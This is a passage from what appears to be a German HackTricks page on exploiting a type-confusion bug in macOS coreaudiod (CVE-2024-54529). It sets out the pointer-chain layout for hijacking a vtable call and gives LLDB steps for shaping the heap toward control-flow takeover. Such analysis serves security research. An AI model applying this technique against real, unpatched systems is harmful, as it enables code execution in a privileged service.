Wenn ein MIG-Handler **ein C++-Objekt anhand einer in einer Mach-Nachricht übermittelten ID abruft** (z. B. aus einer internen Object Map) und dann **ohne Überprüfung des tatsächlichen dynamischen Typs einen bestimmten konkreten Typ voraussetzt**, können spätere virtuelle Aufrufe über vom Angreifer kontrollierte Zeiger ausgeführt werden. Im Dienst `coreaudiod` von `com.apple.audio.audiohald` (CVE-2024-54529) verwendete `_XIOContext_Fetch_Workgroup_Port` das abgerufene `HALS_Object` als `ioct` und führte darüber einen vtable-Aufruf aus:<sup>[[9]](#references)</sup>

```asm
mov rax, qword ptr [rdi]
call qword ptr [rax + 0x168]  ; indirect call through vtable slot
```

Da `rax` aus **mehreren Dereferenzierungen** stammt, erfordert die Ausnutzung eine strukturierte Zeigerkette statt einer einzelnen Überschreibung. Ein funktionierender Aufbau:

1. Im **falsch interpretierten Heap-Objekt** (als `ioct` behandelt) einen **Zeiger bei +0x68** auf vom Angreifer kontrollierten Speicher platzieren.
2. In diesem kontrollierten Speicher einen **Zeiger bei +0x0** auf eine **gefälschte vtable** platzieren.
3. In der gefälschten vtable das **Aufrufziel bei +0x168** eintragen, sodass der Handler beim Dereferenzieren von `[rax+0x168]` zu vom Angreifer ausgewähltem Code springt.

Schematisch:

```
HALS_Object + 0x68  -> controlled_object
*(controlled_object + 0x0) -> fake_vtable
*(fake_vtable + 0x168)     -> RIP target
```

### <span class="translation-source-anchor" id="lldb-triage-to-anchor-the-gadget"></span>LLDB-Triage zur Bestimmung des Gadgets

1. **Einen Breakpoint im Handler setzen, der den Fehler auslöst** (oder `mach_msg`/`dispatch_mig_server`), und den Absturz auslösen, um die Dispatch-Kette zu bestätigen (`HALB_MIGServer_server -> dispatch_mig_server -> _XIOContext_Fetch_Workgroup_Port`).
2. Im Absturz-Frame disassemblieren, um den **Offset des indirekten Aufruf-Slots** zu erfassen (`call qword ptr [rax + 0x168]`).
3. Register und Speicher untersuchen, um zu überprüfen, woher `rdi` (Basisobjekt) und `rax` (Vtable-Zeiger) stammen und ob die oben genannten Offsets mit kontrollierten Daten erreichbar sind.
4. Die Offset-Map nutzen, um den Heap für die Kette **0x68 -> 0x0 -> 0x168** gezielt zu formen und die Typverwechslung in eine zuverlässige Übernahme des Kontrollflusses innerhalb des Mach-Dienstes umzuwandeln.

## <span class="translation-source-anchor" id="references"></span>Quellen

- [1] [Mach-Ports – Darling-Dokumentation](https://docs.darlinghq.org/internals/macos-specifics/mach-ports.html)
- [2] [Code-Injektion unter macOS – knight.sc](https://knight.sc/malware/2019/03/15/code-injection-on-macos.html)
- [3] [knightsc/inject.c – dlopen-Injektion einer dylib in einen entfernten Mach-Task (Gist)](https://gist.github.com/knightsc/45edfc4903a9d2fa9f5905f60b02ce5a)
- [4] [Nicht alle auf einmal sprechen: Privilegienerweiterung unter macOS durch Fälschung von Audit-Tokens – Sector 7](https://sector7.computest.nl/post/2023-10-xpc-audit-token-spoofing/)
- [5] [XNU — `osfmk/mach/message.h` (Mach-Nachrichtenstrukturen und -Flags)](https://github.com/apple-oss-distributions/xnu/blob/main/osfmk/mach/message.h)
- [6] [XNU — `osfmk/mach/mach_port.defs` (MIG-Schnittstelle zur Port-Manipulation)](https://github.com/apple-oss-distributions/xnu/blob/main/osfmk/mach/mach_port.defs)
- [7] [XNU — `osfmk/mach/task.defs` (`task_for_pid`, Thread-/Task-Port-Operationen)](https://github.com/apple-oss-distributions/xnu/blob/main/osfmk/mach/task.defs)
- [8] [task_get_special_port – MIT-Darwin-XNU-Handbuch](https://web.mit.edu/darwin/src/modules/xnu/osfmk/man/task_get_special_port.html)
- [9] [Project Zero – Sound Barrier 2](https://projectzero.google/2026/01/sound-barrier-2.html)
- [10] [Über die Schwachstelle beim Zugriff auf Kernelspeicher durch processor_set_tasks() – reverse.put.as](https://reverse.put.as/2014/05/05/about-the-processor_set_tasks-access-to-kernel-memory-vulnerability/)
- [11] [XNU — `osfmk/ipc/ipc_port.h` (Port-Rechte und interne Strukturen)](https://github.com/apple-oss-distributions/xnu/blob/main/osfmk/ipc/ipc_port.h)

{{#include ../../../../banners/hacktricks-training.md}}
